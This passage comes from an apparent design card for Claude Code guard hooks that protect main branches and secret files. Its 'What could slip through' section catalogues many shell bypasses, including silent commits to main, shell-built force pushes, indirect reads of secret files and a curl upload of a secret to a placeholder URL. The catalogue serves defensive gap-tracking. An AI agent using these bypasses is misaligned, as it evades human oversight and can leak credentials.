table). Every other field (`content`, `prompt`, `body`, `pattern`, a plain-text `args`, `script`, `code` and so on)
counts as prose and is not read.

| Check | Crash or unreadable input | Limit reached |
|---|---|---|
| Settings rules | none of our code runs; Claude Code applies them | – |
| B1 | a command the lexer cannot read is checked as program text (B-R2). After a crash the new checks are skipped; today's ten patterns and the environment-dump check still run. `secret-command-guard.sh` then shows Mark a warning (`systemMessage`): today it drops what the classifier says on a pass, and by Claude Code's documentation stderr on a pass only reaches the debug log. If the old checks crash too, the command passes, as today (ADR 0039: a broken check must not ban the shell) | the folder search refuses |
| B2 | refuses, and says that the check is broken; Bash still works for the repair, and so do the tools that take no path or command field | the folder search refuses |
| B3 | B-R6 | B-R6 |
| Any hook that is switched off, does not start, or passes Claude Code's own limit | the call goes through | the call goes through |

### Decision: full lock (Mark, 2026-12-21)

**The Mac-level lock also covers apps that Claude starts. Apps that need `.env` are started by hand in Terminal.**
There are no exceptions for named start commands. This settles the plan only; it is not `gate confirmed`.

The lock cannot tell Claude reading a secret from an app reading its own settings. A development server or
`docker compose` started **by Claude** could not load `.env`. In the 72 hours, Claude ran at most 39 commands
matching app starts (14 dev server, 20 `docker compose`, 5 `uvicorn`, by text search); how many need `.env` is
unknown.

- **Full lock (chosen):** Mark starts those apps in his own Terminal. This is the only choice that matches
  "never".
- **Exceptions for named start commands (rejected):** convenient, but an app Claude starts could print the secret.

**What this means for `secret-gate override`.** The approval still clears a refusal by the text check, such as a false
alarm. Once B3 is on it never opens a listed file. Mark reads such a file himself in his own Terminal, not with `!` in
Claude Code, because Claude sees that output. B2 has no approval route; a false alarm there is cleared by switching
the check off for up to 8 hours.

## What could slip through

Part A:

A line that passes only reads and fetches, so A1 opens no new way to change a branch, but for
`fetch` in a mirror (see "Also open in Part A"). **These ways to reach `main`,
or to force a push, are open today and stay open.** Each was put to the live guard and to the prototype, with the same
answer, and tried in bash and zsh on throwaway repositories. "Silent" means that no question comes, today or after A1.

| Way | Answer |
|---|---|
| **The folder is given in another way than by one written-out `cd` at the very start:** a second `cd`; a `cd` behind another step, in brackets, braces or an `if`; a `cd` with `-P`, `--`, `>/dev/null` or a comment next to it, or with a comment line above it; `pushd`, or `chdir` in zsh; a relative path, a variable or `$(...)` as its folder; a path with a backslash (`my\ repo`), with an accented letter outside quotes, or with an apostrophe in double quotes; `HOME=<other>; cd ~/feat`; `GIT_DIR=<main>/.git git commit`; `cd ~` or `cd ~/` with nothing behind it; `command cd`, `builtin cd`, `\cd`, `"cd"` or `X=1 cd`; the word `cd` anywhere behind it, also as a message (`cd <main> && git commit -m cd`) | silent |
| **git stands behind another word:** `if`, `while`, `!`, `do` in a loop (`for F in <main>; do git -C $F commit …`), `env`, `timeout 5`, `time -p`, `command -p`, `noglob`, `exec -a`, `nice`, `caffeinate`, `xargs`, `find -exec`, `bash -c '…'`, `eval '…'`, `trap '…'` | silent, also with `-C` |
| **git or its command is not in the text:** `$G`, `$(echo git)`, `/usr/bin/gi?`, `git-commit`, `git $S`, `git {commit,-mx}`, `git $C <main> commit`, `git push $F` | silent; asks when the text shows both `git` and `-C`, as in `git -C <main> $S` |
| **The command stands inside `"$(...)"` or backticks** | silent, also with `-C` |
| **The shared lexer misses it:** on the line after a comment that ends in `\` or after a line that ends in `\\`; after `$'\''`; behind a redirection that starts a line, such as `echo hi` and, on the next line, `>/dev/null git commit -m x`. That one also commits on `main` from a session on `main`; between two heredocs that hold one apostrophe each (`It's`, `don't`) | silent, also with `-C` |
| **A forced push that only the shell puts together:** `git push origin $'+HEAD'`, `git push $'--force' origin HEAD`, `git push origin {+HEAD,feat/x}`, `git push origin ${X:-+HEAD}` | silent; asks with `-C` |
| **A shell alias of this machine:** `gcmsg x`, `gc -m x`, `gpf! origin HEAD` | silent |
| **Another command moves `main`:** `merge`, `cherry-pick`, `revert`, `rebase` or `pull` there; `git push origin HEAD:main` or `--mirror`; `git switch main && git commit`; `update-ref`; `send-pack --force`; a `+` in the setting `remote.origin.push`; an alias such as `git ci`; a write into the git folder (`echo 'ref: refs/heads/main' > "$D/HEAD"`) | silent; asks when a step has `-C` |
| **A forced push with joined or shortened options:** `git push -fq`, `git push -uf`, `git push --forc` | silent; asks with `-C` |
| **`-C` with a variable or a relative path, or twice, or a folder with a new line in its name; `--git-dir`; another option before the command**, as in `git -c a.b=c push --force` | a commit asks; some such options, `--no-pager` among them, get the refusal. A forced push is refused (A-R7), but for `--git-dir` and options such as `-c` before the command, which ask |

**Proposed as a task of its own: the blind spots of the shared lexer** (`hooks/lib/shell_segments.py`). Every guard
that reads commands with it has them, `doc-guard` and `merge-guard` among them (measured). A repair there closes the
fifth row for all of them, and most of the same row under Part B. The task has no card yet.

Also open in Part A:

- Another session switches the folder to main between the check and the commit.
- With the text setting `LC_ALL=en_US.US-ASCII`, a command that holds an accented letter is not read at all, so a
  forced push in it is silent (measured on 2026-12-27; no row pins it). Older than this card, but for one case: with
  `PYTHONUTF8=1` or `PYTHONIOENCODING=utf-8` beside it the guard used to refuse, and `-I` ignores those two. `C`,
  `POSIX`, UTF-8 and ISO8859-1 refuse it, and this machine uses UTF-8. To be repaired with the Python calls of the other hooks.
- A repository's own git settings or hooks, and the user's, can run programs during an allowed step, and in a mirror
  `fetch` moves the local branches (measured). A commit made only in the mirror, on a branch the server also has, is then
  held by no branch; a bare repository that fetches onto its own branches does the same (measured by the judge). Mark was
  told and accepted it on 2026-12-28.
- A plain `fetch` also deletes when the settings of the folder or the user ask for it: with `fetch.prune` or
  `remote.<name>.prune` in a mirror every branch and tag that exists only there, and with `fetch.prune` and
  `fetch.pruneTags` together (or their `remote.<name>` forms) the tags that exist only in an ordinary clone (measured). This machine has none of these
  settings, globally or in the 9 repositories looked at. Mark, 2026-12-27: `-p` and `--prune` ask, this stays a gap.
- A `core.fsmonitor` program of the judged folder also runs while the guard judges a commit there, before any question
  (measured in round 2). Before A1 the guard started none there. Mark, 2026-12-27: ship, and repair it in the next change.
- `git-guard` sees only the Bash tool. A command given to another tool, such as `Monitor`, is not seen, as today.
- `cat`, `grep` and the like may read any file on a line that passes, `<folder>/.git/config` with a stored token among
  them. Without a `-C` step such a line is silent today. The token rules of A-R2 hold for git's own commands only.
- `fetch` and `ls-remote` print a token that stands as the user name in an address (`https://TOKEN@host/...`) when the
  server turns it down (measured in round 2). The check does not know the address. Such a `git fetch` without `-C` is
  silent today. Mark accepted this on 2026-12-27.
- A checkout whose HEAD says `Main` or `MASTER`, as after `git switch Main` on a Mac disk: the name is compared letter
  for letter, so a commit there moves `main` unseen, as today.
- `cd <link>/../repo`, when the folder worked out from the text does not exist: bash then goes to the one on disk and
  committed on `main` there, unseen (measured). zsh, Claude's shell here, stops with an error.
- A folder that git cannot open counts as in no repository: with `cd` that is silent, with `-C` it asks.
- A look-up written after `do` in a loop (`for O in --output=f; do git -C <folder> diff $O; done`) passes, as it does
  today, and wrote a file in the test. The live lexer does not see the `-C` there, so today's question never comes up.
- A commit or push made by a script file, or by Python, Node or other text that is not shell, is not seen, as today.
- A commit with no `cd` on its own line is judged in the folder Claude Code reports, which can be one `cd` behind.
- Without `-C`, `doc-guard` still does not see files that are added on the same line as the commit, or named after
  `--` (measured). 60 of the 147 plain commits in the 72 hours added on the same line. With `-C` such lines ask, as
  every commit with `-C` does.

Part B, after B1 to B3:
- B1 reads text, with the shared lexer. **Until B3 is on, these ways to read a file such as `app.secret` get through**
  (each put to the prototype; what was added after B1 was built is pinned by rows, mostly "still gets through B1" ones, of
  `hooks/lib/secret_reads.test.py`, which holds more examples, unless the line says otherwise):
  - **Everyday:** `grep -5` in Claude's shell also searches the current folder and the folders below it, hidden files
    too, even behind a pipe: `git log --oneline | grep -5 KEY`;
  - **Everyday:** a default that holds another variable or `$(...)`: `cat "${1:-${PWD}/.env}"`;
  - **Everyday:** a plain `grep` (no `-r`) on a folder that the text does not make clear: `grep KEY "$PWD"`;
  - **Everyday:** a program that opens the file by itself, a script file among them: `make show` with `include .env` in
    the Makefile;
  - the name is handed over as text: `echo app.secret | xargs cat`, `xargs cat <<< app.secret`,
    `ls | grep app.secret | xargs cat`, `cat $(printf %s app.secret)`;
  - the name is put together at run time: `A=.en; cat ${A}v`;
  - it stands in a heredoc that no shell or interpreter reads, as in `cat <<E` with `$(cat app.secret)` in the body,
    or behind a `<<'X'` that is only text in quotes;
  - the shared lexer misses the step (fifth row of the table above), or a search or a wildcard stands inside
    `"$(...)"` or backticks: `echo "$(grep -rn KEY proj)"`. A listed name written out there is refused, but for the next line;
  - a quoted `(` inside a quoted substitution, in front of the listed name: `echo "$(sed 's/(/x/' ../keys/app.secret)"`
    (found by the judge on 2e94e10; `main` passes it too);
  - the command takes a whole folder, or a link, and never names the file: `diff -r proj other`,
    `git diff --no-index proj other`, `find proj -type f | xargs cat`, `tar` or `cp -r` of the
    folder, a wildcard inside `zsh -c '…'`, `pushd proj; cat *`, and `cat` on an existing link to a listed file.
    `git diff <empty folder> <proj>` without `-C` does the same, silently, as today. With `-C` it keeps asking (A-R2), but
    for two forms that **ask today and pass from A1 on**, both with `<plain>` in no repository, such as a folder that only
    holds projects, and `<a>` and `<b>` plain names in it: `W=<plain>; git -C "$W" diff <a> <b>`, and
    `cd <plain>; git -C <repo> status; git diff <a> <b>`, also with the `cd` further on in the line, or with none when the
    session is in `<plain>`.
  - (`cat .e{nv,x}` and `grep -d recurse KEY proj`, listed above until B1 was built, are refused now.)
  - the folder is in a variable the check does not fill, or in a loop: `cat "$PWD"/*`;
  - a `cd` that is unknown, fails, or does not run in this shell: `cd nosuch; cat *`;
  - a wildcard or a `find` folder behind a substitution: `cat < $(pwd)/.env*`;
  - text becomes a program elsewhere on the line: `echo 'cat app.secret' | sh`;
  - an option or a small language opens the file: `sed 'r app.secret' notes.txt` (also awk `getline`, sqlite3
    `readfile`, `trap`, `env -S`, `make -f -`, `vim -c`, a git alias);
  - program text that lists the folder itself: `python3 -c` with `glob.glob('.e*')` or `os.listdir('.')`;
  - an interpreter or a runner the check does not know: `$PY -c "..."`, `uv run -`, `tmux new '...'`;
  - a search inside `bash -c` or `eval`: `bash -c 'grep -rn KEY proj'`;
  - other words in front of a search: `arch -arm64 grep -rn KEY proj` (also `xcrun`, `script -q`, `exec -a`,
    `nocorrect`, `timeout $T`);
  - the command or an option is in a variable or a function: `GREP=grep; $GREP -rn KEY proj`;
  - a variable that the shell changes by itself or by an unusual command: `REPLY=src; read <<< ../proj; grep -rn KEY $REPLY`
    (also `print -v`, `set -A`, `${W::=x}`, `OLDPWD`);
  - a search that follows links: `rg -L KEY` (also `find -L`, `grep -S`, `grep -R`);
  - dot files switched on for `*`: `shopt -s dotglob; cat *`, `setopt globdots`;
  - zsh patterns with `(a|b)`: `cat *.(txt|secret)`;
  - braces with a space inside, or braces where `grep` expects its pattern: `cat {"my notes.txt",app.secret}`,
    `grep {KEY,app.secret}`;
  - a git wildcard path, whose `*` matches dot files: `git grep --no-index KEY -- 'proj/*'`;
  - the line itself puts the file there first: `cp -R keys k2 && cat k2/*` (also `ln -s`);
  - `curl` with more behind the file name: `curl -F "f=@app.secret;type=text/plain" <url>`;
  - grep over compressed files: `zgrep -rn KEY proj`, `bzgrep`;
  - the shared lexer drops the quotes around an operator: `sort -t '>' .env`;
  - `rg` behind a pipe whose input is closed: `ls | rg KEY <&-`;
  - a wildcard right behind a variable that turns out empty: `cat $X.e*`;
  - backticks inside double quotes that hold quoted spaces themselves:
    ``echo "`cat "z " notes.txt "a " a.py ../keys/app.secret | tr -d ";"`"``;
  - a listed name with a space in it, in quotes (see "Contract, Part B"): `cat "my keys.secret"`;
  - contrived spellings: `find -LX`, `-f` or `-O3` before the folder, a folder behind the first test, a search after
    `-exec rm {} ;` written without the backslash, `stdbuf -o L grep`, `git grep --untrack`, `perl -0e`,
    `python3 -m timeit`, `curl file://...#x`, `cat ${:-app.secret}`, `cat [a[[:alpha:]]*`, `sed {p,app.secret}`,
    `chdir`, `cd old new`, `case` inside brackets, a `-g` next to `grep --include`.
- An approval (`secret-gate override`) is tied to the session and the exact text of a command, not to a folder. One given
  for `cat *` clears one run of that text in any folder.
- A program that was already running outside the lock and reads the file for Claude: a tmux server (measured by the
  judge), Docker mounting the folder, an app driven by `osascript` or `open`.
- A secret already copied under an ordinary name, or pasted into another file.
- A secret committed to git history and read by a script. B1 catches only commands that name it. `git log -p`,
  `git grep`, `git diff` and `git show <commit>` print one without naming it. The lock does not help, because git
  reads its own store. With `-C` these ask today; from A1 on they pass.
- The shell startup files, `credentials.json` and `Application Support` credentials, except when a command names them.
  A folder search and a wildcard do not look for these names: `cat ~/.zsh*` passes (measured with the classifier).
- What Mark types after `!` in Claude Code: it runs outside Claude Code's sandbox, and Claude sees the output.
- MCP servers and hooks, which run outside the lock. B2 checks what they are asked for, not what they do.
- Code handed to another tool in a field that B2 counts as prose, such as `script` or `code`.
- An app already running that prints a secret to its log or web page, and secrets already in the environment.
- Other machines (SSH, containers with the file already inside).
- Someone turning a protection off. The settings and hooks are plain files Claude could edit. This raises the
  floor on accidents; it is not a wall against a determined program.

## Decisions for Mark at the gate

Each default is already written into this card. `gate confirmed` accepts them all, unless Mark changes one first. The
last row waits for B3.0.

**Mark confirmed these defaults on 2026-12-23**, the last row excepted. The rows on `git diff` and on `rg` were put to him
later that day, one by one, and hold his answers. That settles the plan only; it is not
`gate confirmed`.

| Question | Default in this card | Other choice | Why the default |
|---|---|---|---|
| `cd <feature folder> && git commit` from a session on `main`, refused today | stays refused | let it pass | nothing new passes silently; `git -C` does the same job after today's question |
| `git push origin +HEAD`, or `--force` next to `--force-with-lease`, without `-C`; both pass today | refused on every branch, like `--force` | refuse it only with `-C` | it is the same force push; none of the 176 pushes in the 72 hours used either |
| `cd <folder on main> \|\| exit 1; git commit`, passes today | refused, like the same line with `&&` | leave it silent, and list it | it is the same written-out `cd`; 143 of the 8,105 commands start that way, and in the 72 hours it would have refused nothing more |
| `merge`, `cherry-pick` or `revert` on `main` without `-C`, passes today | no change | ask | outside the two fixes Mark approved |
| The other ways to reach `main` that are silent today (table under "What could slip through") | stay silent, and are listed | ask; the rules for it are in the companion file | Mark chose the small version on 2026-12-22 |
| A folder variable without quotes, `git -C $W log` | asks; the rules text tells Claude to write `"$W"` | let it pass when the line starts with `W=/path;` and sets `W` nowhere else: 22 of the 135 instead of 19, and 1,116 of the older ones instead of 833 | the quotes do the same job, and in the earlier drafts rules about variables let a commit through |
| `git -C <repo> diff <folder> <folder>`, with a folder outside the repository | asks, as today. **Mark chose this on 2026-12-23** | let it pass until B3 is on | it can print a secret file that was never committed; none of the 135 stops and none of the older commands would have asked more |
| `git -C <plain> diff <a> <b>`, with `<plain>` in no repository | asks when `<plain>` is written out; `"$W"` stays a listed gap until B3 is on. **Mark chose this on 2026-12-23** | ask for `"$W"` too: about 24 more of the older commands; or let both pass | written out it costs at most 6 of the 839 older commands |
| `rg` over a folder that holds a listed file | refused unless a `!` glob leaves the file out, as for `grep -r`. **Mark chose this on 2026-12-23** | a list of the options that make `rg` read names with a dot | that list was wrong in two rounds |
| Another program next to a look-up, such as `python3 x.py` or `npm` | asks | let every program pass that is not on a list of those that start another program or change the shell: 22 of the 135 instead of 19 | such a list is never complete, and a line that passes could then change files |
| An output file next to a look-up, such as `> out.txt` | asks | let it pass unless its path names `.git`: none of the 135 more, 60 of the older ones | a path that does not spell `.git` can still reach a repository's `HEAD` |
| The blind spots of the shared lexer | a task of its own, for every guard that uses it | repair the lexer in this card first | they are open in all those guards today, and A1 neither opens nor widens them |
| `config --list`, in the approved look-up list; also a remote's key, and `ls-remote` without a remote name | asks | let it pass | they print stored tokens |
| What a broken secret check does | B1 falls back to today's checks and warns Mark; B2 refuses, except for tools that take no path or command field, such as a question to Mark | B2 lets the call through | a broken B1 must not ban the shell; with B2 broken, Bash still works for the repair |
| `grep -r` in a project that holds a listed file, until B3 is on | refused, unless the command excludes the file | leave it open until B3 | it printed the dummies when tried live |
| `<name>.env.<anything>`, such as `prod.env.local` | on the list | leave it off | it can hold the same keys as `prod.env`; the cost is a code file named like `app.env.ts` |
| Shell startup files, `credentials.json`, `Application Support` credentials | only today's kind of check, on a command's text | add them to the settings rules and B2 | Mark named `.env`, `.secret` and `.secrets`; reading anything else stays allowed |
| `secret-gate override` once B3 is on | clears a false alarm, never opens a listed file | an exception in the lock | "never", with no exceptions |
| A committed secret printed without its name (`git log -p`, `git grep`) | listed as a gap | ask for each such look-up | they are everyday look-ups, and a check would have to search the whole history |
| **After B3.0:** which lock, or none | not chosen here; the chosen lock gets its contract in `planning`, with a new `gate confirmed` (B-R4) | – | Claude Code's sandbox can refuse when it cannot start, but also limits writes, network and Docker. `sandbox-exec` limits only the listed files, but is deprecated and depends on a hook. `onFailure: "block"` would make a crashed or timed-out hook refuse; Mark declined it for the guards (ADR 0057) |

## Scenarios

```gherkin
Scenario Outline: a plain line of look-ups and fetches passes (paths shortened)
  Given a session with quiet off
  When Claude runs <line>
  Then git-guard prints nothing
  Examples:
    | line |
    | P="<repo>"; git -C "$P" log -3; git -C "$P" worktree list \| grep x; git -C "$P" ls-remote origin 'refs/heads/*x*'; gh pr list --state all |
    | G=<wt>; git -C "$G" fetch -q origin; echo "$(git -C "$G" rev-parse HEAD)"; cd "<repo>" && gh pr view 190 |
    | git -C <feat> status --short 2>&1 \| head -5; echo "rc=$?" |
    | git -C <feat> log -3 --format='%h {a,b} $x *' HEAD~1 -- '*.js' |
    | git -C <feat> show HEAD:a.js \| sed -n '1,5p' |
    | git -C <feat> diff --stat HEAD~1..HEAD -- a.js sub/b.js |
    | git -C <feat> diff HEAD~1 HEAD |
    | git -C <feat> rev-parse '@{u}' |
    | git -C <feat> branch --list 'feat/*' && git -C <feat> fetch 2>/dev/null |

Scenario Outline: Mark's other two waiting commands keep asking
  Given a session with quiet off
  When Claude runs <line>
  Then git-guard asks today's question
  Examples:
    | line |
    | G=<wt>; git -C $G fetch -q origin; echo "$(git -C $G rev-parse HEAD)"; cd "<repo>" && gh pr view 190 |
    | W=<wt>; git -C "$W" push origin HEAD 2>&1 \| tail -1; cd "$W" && git hash-object docs/x.md |

Scenario Outline: main and force pushes are refused
  Given <main> is on main with source code staged, and <feat> is on feat/x
  And <detached> has source code staged and no branch checked out
  And <link> is a link inside <main> to a folder inside <feat>
  And <newline> stands for a line break
  When Claude runs <line>
  Then git-guard refuses it, with quiet on or off
  Examples:
    | line |
    | cd <main> && git commit -m x |
    | cd "<main>"<newline>git commit -m x |
    | cd <main> \|\| exit 1; git commit -m x |
    | cd <link>/.. && git commit -m x |
    | cd <main> && /usr/bin/git commit -m x |
    | cd <detached> && git commit -m x |
    | git -C <main> commit -m x |
    | git -C <main> commit -m x; cd <feat> |
    | echo $((echo hi); git -C <main> commit -qam x; (echo x)) |
    | git -C <feat> push --force origin HEAD |
    | git -C <feat> push origin +HEAD |
    | git push origin +HEAD |
    | git push --force-with-lease --force origin HEAD |

Scenario: a documentation commit on main still works
  Given <main> is on main with only docs/a.md staged
  When Claude runs "cd <main> && git commit -m x"
  Then git-guard does not refuse it

Scenario: the exemption also reads the paths after "--"
  Given <main> is on main with nothing staged
  When Claude runs "cd <main> && git commit -m x -- docs/a.md"
  Then git-guard does not refuse it

Scenario: a session on main gains no silent commit
  Given the session's own folder is on main
  When Claude runs "cd <feat> && git commit -m x"
  Then git-guard refuses it

Scenario Outline: what the two fixes leave alone
  Given the session's own folder is on a feature branch
  And <docs> is on main with only docs/a.md staged, and <plain> is an empty folder outside any repository
  When Claude runs <line>
  Then git-guard answers <answer>
  Examples:
    | line | answer |
    | cd <feat> && git commit -m x | silent |
    | cd <plain> && git init -q . && git commit -q --allow-empty -m x | silent |
    | git -C <feat> commit -m x | ask |
    | git -C <docs> commit -m x | ask |
    | git -C <main> push --force-with-lease origin HEAD | ask |

Scenario: quiet silences only today's question
  Given the session's own folder is on a feature branch, and quiet is on
  When Claude runs "git -C <main> commit -m x"
  Then git-guard refuses it
  And "git -C <feat> commit -m x" passes with no question, as today

Scenario: a broken check opens nothing
  Given git_folder_check.py crashes, prints something unknown or runs past its limit
  When Claude runs "git -C <feat> status"
  Then git-guard asks today's question
  And "cd <main> && git commit -m x" asks, and the question says that the check is broken
  And "cd <main> && git push --force" is still refused

Scenario: a file in the project cannot stand in for Python's own
  Given the session's folder holds a types.py or a json.py
  When Claude runs "git push --force origin HEAD"
  Then git-guard refuses it
  And the file in the folder is not run

Scenario Outline: doubtful lines still ask
  Given <newline> stands for a line break
  When Claude runs <line>
  Then git-guard asks
  Examples:
    | line |
    | echo $((echo hi); git -C <feat> branch newname; (echo x)) |
    | git -C <feat> shortlog --since -- --output=a.js HEAD |
    | git -C <feat> blame --since -- --output=.git/HEAD a.js |
    | git -C <feat> grep -e -- -O/tmp/x |
    | git -C <feat> branch --sort --contains NAME |
    | git -C <feat> branch 10>/dev/null |
    | git -C <feat> branch 7 > /dev/null |
    | git -C <feat> branch -v newname |
    | git -C <feat> diff --stat -- --output=out.txt |
    | git -C <feat> diff {--output=out.txt,HEAD} |
    | git -C <feat> diff * |
    | git -C <feat> diff ''^x |
    | O=--output=out.txt; git -C <feat> diff "$O" |
    | git -C <feat> diff $(echo --output=out.txt) |
    | git -C $W log -3; W=<feat> |
    | git -C $(echo <main> commit -a -m) log |
    | set -- <main> commit -a -m; git -C "$@" log |
    | W="X='a[$(git -C <main> commit -qam x)]'"; git -C <feat> log |
    | W=abc; X='W[$(git -C <main> commit -qam x)]'; git -C <feat> log -1; echo "$W[X]" |
    | W='a[$(git -C <main> commit -qam x)]'; X=b; git -C <feat> log -1; echo $W:s/a/$X/ |
    | echo "$W[PATH=5]"; git -C <feat> status |
    | git -C c^x log -q |
    | echo '$(echo '; git -C <feat> branch newname; echo ')' |
    | git -C <feat> status # note \<newline>git -C <feat> commit -m x |
    | git -C <feat> status; echo a\\<newline>git -C <feat> commit -m x |
    | git -C <feat> status; echo $'\'' ; git -C <feat> commit -m x #' |
    | echo "<<'X'"; git -C <feat> status<newline>$(echo GIT) -C <feat> reset --hard<newline>X |
    | git -C <feat> status<newline>>/dev/null git -C <feat> commit -m x |
    | git -C <feat> status > <main>/.git/HEAD |
    | git -C <feat> log -1 \| tee out.txt |
    | git -C <feat> status; python3 x.py |
    | G=git; git -C <feat> status; $G -C <feat> reset --hard |
    | git -C <feat> status; env git -C <feat> reset --hard |
    | PATH=/tmp/x; git -C <feat> status |
    | printf -v PATH %s /tmp/x; git -C <feat> status |
    | alias -g HEAD=--output=out.txt<newline>git -C <feat> diff HEAD |
    | git -C <feat> status; gh api -X PUT repos/o/r/pulls/5/merge |
    | git -C <feat> status; gh pr view 3 --web |
    | W=--web; git -C <feat> status; gh pr view 3 $W |
    | git -C <feat> diff <plain> <main> |
    | git -C <feat> diff --stat -p -- ../plain ../main |
    | git -C <feat> diff a.js sub/../../main/a.js |
    | git -C <feat> diff ~/x ~/y |
    | git -C <other> diff feat docs |
    | git -C <other> diff --stat -p -- feat docs |
    | git -C <missing> diff feat docs |
    | git -C <feat> status; gh pr merge 3 |
    | git -C <feat> status; sed -n 1p -e p a.js |
    | git -C <feat> status; sed -n 1p "$S" a.js |
    | git -C <feat> status; gh pr view 1 --json title --jq env |
    | git -C <feat> log -1 --format='%G?' |
    | git -C <feat> for-each-ref --format='%(push:remotename)' |
    | git -C <feat> rev-parse '@{push}' |
    | git -C '~/feat' diff HEAD~1 HEAD |
    | git -C <feat> fetch origin main:main |
    | git -C <feat> fetch -p |
    | git -C <feat> fetch --all --prune |
    | git -C <feat> ls-remote --upload-pack=/tmp/x origin |
    | git -C <feat> ls-remote |
    | git -C <feat> config --get remote.origin.URL |
    | git -C <feat> reflog drop refs/heads/feat/x |
    | git -C <feat> stash list -- --output=out.txt |
    | git -C <feat> cat-file --te HEAD:a.js |
    | git -C <feat> switch main && git -C <feat> commit -m x |

Scenario Outline: a listed gap is as open as before (one or more rows for each row of the table)
  Given the session's own folder is on a feature branch
  When Claude runs <line>
  Then git-guard answers <answer>, as today
  Examples:
    | line | answer |
    | cd <main> && cd . && git commit -m x | silent |
    | W=<main>; cd "$W" && git commit -m x | silent |
    | for F in <main>; do git -C $F commit -m x; done | silent |
    | if git -C <main> commit -m x; then echo ok; fi | silent |
    | S=commit; cd <main> && git $S -m x | silent |
    | G=git; $G -C <main> commit -m x | silent |
    | echo "$(git -C <main> commit -m x)" | silent |
    | echo hi<newline>>/dev/null git -C <main> commit -m x | silent |
    | cd <main> && git merge feat/x | silent |
    | git push -fq origin HEAD | silent |
    | git push --forc origin HEAD | silent |
    | W=<main>; git -C "$W" commit -m x | ask |
    | git -c a.b=c push --force origin HEAD | ask |

Scenario Outline: a dummy secret is never shown
  Given a dummy file at <path> holding the text DUMMY
  When Claude tries the Read tool, cat, "<", a variable, a wildcard, grep -r, a copy and a rename, from B1 on
  And a Python program that opens it, from B3 on
  Then DUMMY never appears in any result
  Examples:
    | path |
    | proj/.env |
    | proj/.env/key |
    | proj/.secret |
    | proj/.secret/key |
    | proj/.secrets |
    | proj/.secrets/key |
    | proj/app.secret |
    | proj/prod.env |
    | proj/prod.env.local |
    | proj/.secret.example |
    | proj/.ENV |

Scenario: a committed secret is not shown by name
  Given <feat> has a committed dummy .env
  When Claude runs "git -C <feat> show HEAD:.env"
  Then secret-command-guard refuses it, and DUMMY never appears in any result

Scenario Outline: writing about secrets stays possible
  Given the folder holds no listed file
  When Claude runs <line>
  Then secret-command-guard does not refuse it
  Examples:
    | line |
    | git commit -m "explain how .env is loaded" |
    | gh pr create --title x --body "never commit .secrets here" |
    | grep -rn "import.meta.env" src |
    | cat * |

Scenario Outline: a search passes when it leaves the listed file out
  Given proj holds a dummy .env, and B3 is not on yet (B3.1 takes this check out again)
  When Claude runs <line>
  Then secret-command-guard answers <answer>
  Examples:
    | line | answer |
    | grep -rn --exclude=.env KEY proj | pass |
    | grep -rn --include=.env KEY proj | refuse |
    | grep -rn KEY proj | refuse |
    | rg KEY proj | refuse |
    | rg -g '!.env' KEY proj | pass |
    | rg --hidden --glob='!.env' KEY proj | pass |
    | rg -t json KEY proj | refuse |
    | rg -ng '*' KEY proj | refuse |
    | rg --iglob '*' -g '!.env' KEY proj | refuse |
    | cd proj && rg --hidden -g '!x' KEY | refuse |
    | cd proj && grep -rn -A 3 KEY | refuse |
    | cd proj && grep -rn -A 3 notes.txt | refuse |
    | grep -rnA3 KEY proj | refuse |
    | cd clean && grep -rn KEY ../pro* | refuse |
    | cd clean && grep -rn KEY src | pass |
    | rg --hidden KEY proj -- -g '!.env' | refuse |
    | grep -rn --include='*.{env,txt}' KEY proj | refuse |
    | grep -rn --include='*.txt' KEY proj | pass |
    | grep -rn --exclude=.env --exclude='!.env' KEY proj | refuse |
    | grep -rn --exclude=.env --include='*' KEY proj | refuse |
    | find proj -name '*.txt' -o -type f -exec cat {} + | refuse |
    | find proj -name '*.txt' -exec cat {} + | pass |
    | rg -uu KEY proj | refuse |
    | rg -. KEY proj | refuse |
    | rg -g '*' KEY proj | refuse |
    | rg --glob='.*' KEY proj | refuse |
    | rg --iglob '*ENV*' KEY proj | refuse |
    | rg -g '!.env' -g '*' KEY proj | refuse |
    | rg -g '*.py' KEY proj | refuse |

Scenario Outline: a filter that leaves the listed file in does not count
  Given <folder> holds a dummy <file>, and B3 is not on yet (B3.1 takes this check out again)
  When Claude runs <line>
  Then secret-command-guard refuses it
  Examples:
    | folder | file | line |
    | proj2 | .env/key | grep -rn --exclude=.env KEY proj2 |
    | proj3 | .ENV | grep -rn --exclude=.env KEY proj3 |

Scenario Outline: tools other than Bash
  Given proj holds a dummy .env, and any-tool stands for an MCP tool
  When Claude calls <tool> with <input>
  Then secret-path-guard answers <answer>
  Examples:
    | tool | input | answer |
    | Read | file_path proj/app.secret | refuse |
    | Grep | path proj | refuse |
    | Grep | path proj, glob !.env | pass |
    | Grep | path proj, glob *.py | pass |
    | Grep | path proj, glob **/*.py | pass |
    | Grep | path proj, glob **/* | refuse |
    | Grep | path proj, glob *.{env,py} | refuse |
    | Monitor | command "tail -f proj/.env" | refuse |
    | any-tool | files[0].path proj/prod.env | refuse |
    | any-tool | args ["-c", "cat proj/.env"] | refuse |
    | Write | file_path docs/a.md, content that mentions .env | pass |
    | Skill | args "explain how .env is loaded" | pass |

Scenario: a broken secret check
  Given secret_names.py cannot be loaded
  When Claude runs "cat proj/.env"
  Then today's patterns still refuse it
  And the Read tool is refused with a message that the check is broken
  And a question to Mark (AskUserQuestion) is not refused

Scenario: the lock cannot start
  Given B3 is on and its lock cannot start
  When Claude runs "cat proj/notes.txt"
  Then the command does not run, and the message says why

Scenario: an app Claude starts cannot load a secret file
  Given a dummy app that loads proj/.env when it starts, and B3 is on
  When Claude starts the app
  Then the app cannot open proj/.env, and DUMMY never appears in any result

Scenario Outline: ordinary files stay readable
  Given a file at <path>
  When Claude reads it with the Read tool and with cat
  Then its text is shown
  Examples:
    | path |
    | proj/secrets.py |
    | proj/secret-santa.txt |
    | another-project/README.md |

Scenario: a template file stays readable by commands
  Given a file at proj/.env.example
  When Claude runs "cat proj/.env.example"
  Then its text is shown
```

## Test plan

- Tests are written first, seen failing, and never edited in the same step as the code.
- Only dummy files, made by the test in its own temporary folder and removed after. No test names, opens or lists a
  real secret file.
- Part A, four tests of the pattern and the lists:
  1. **Replay** the 135 stops and the older `-C` commands, and list every result that changed.
  2. **A sweep with real git** over every listed command with every listed option, before every kind of ending, on
     throwaway repositories. Nothing on disk may change, except what `fetch` brings and git's own refresh of its index.
  3. **Made-up lines with real git:** odd quotes, comments, brackets, redirections, variables and hidden commits.
     Every line that passes runs in bash and in zsh, with the options of Claude's shell and with `extendedglob`. Again
